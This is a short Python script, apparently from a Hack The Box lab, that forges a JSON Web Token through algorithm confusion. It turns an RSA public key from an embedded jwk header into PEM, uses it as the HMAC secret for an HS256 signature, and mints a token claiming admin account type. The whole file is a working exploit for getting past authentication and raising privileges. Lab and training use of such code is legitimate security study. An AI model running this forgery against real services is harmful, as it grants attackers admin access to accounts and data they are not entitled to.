import json
from jwt.algorithms import RSAAlgorithm
import base64, hmac, hashlib, time
from cryptography.hazmat.primitives import serialization

# the jwk dict from the token header (paste it, or pull header[1] and b64-decode)
jwk = {
    "alg": "HS256",
    "e": "AQAB",
    "kty": "RSA",
    "n": "19eqNrdophI1PyIeMdRsJUEWjkQK9FJRBD6cMsCmxEwR5xlpgKtzrbHXqrT8UyVinYS9WuwVnkOB7k8lKKxbHjE2FVwxGWp6qbUxAcUX-Pje6GGUeZ4Zi9_Y0DeH-gqWY1URv2ZllaKxhNMZ51vaKt3GwnG2vvPhK9f3mZS5g8JAM222CamJ0dvEBS-q6eWNGppnHSKKR8PXIDutgpRihf1SDQ0iHUEX9dU5Uof5Y8FufrRZ98XYdgavjkXOgoILM2zO_33tNGrNPUOYGci82BvrJie1w5L5UklM2_qWsXGBEGm5h4yGk3axS-2YbkZUsGdALdltx6hBmwRSJHDCqQ"
}

pub = RSAAlgorithm.from_jwk(json.dumps(jwk))
pem = pub.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)

# JWT Payload
jwt_payload = {
  "user": "htb-stdnt",
  "accountType": "admin",
  "id": 1234,
  "iat": int(time.time()) 
}

# Crashes intentionally
# token = jwt.encode(jwt_payload, pem, algorithm='HS256', headers={'jwk': jwk})

header = {
    "alg": "HS256",
    "jwk": jwk,
    "typ": "JWT"
}

save = base64.urlsafe_b64encode(json.dumps(header,).encode()).rstrip(b'=') + b'.' + \
       base64.urlsafe_b64encode(json.dumps(jwt_payload).encode()).rstrip(b'=')
        
sig = base64.urlsafe_b64encode(hmac.new(pem, save, hashlib.sha256).digest()).rstrip(b'=')
token = (save + b'.' + sig).decode()
print(token)